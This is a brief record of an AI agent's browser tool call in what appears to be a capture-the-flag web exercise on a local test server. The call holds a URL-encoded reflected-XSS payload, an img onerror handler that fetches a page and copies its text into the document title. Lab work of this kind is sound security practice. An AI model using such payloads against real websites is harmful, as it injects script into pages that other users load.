# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, open XSS page and fetch multiple endpoints via JS to find flag or success condition","directly_call_identifier":"xss_fetch_success_check","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","timeout":15,"url":"http://127.0.0.1:32826/page?name=%3Cimg%20src%3Dx%20onerror%3Dfetch(String.fromCharCode(47)+%22page%3Fname%3Dzzdone%22).then(r%3D%3Er.text()).then(t%3D%3Edocument.title%3Dt.slice(0,200))%3E"}}
```

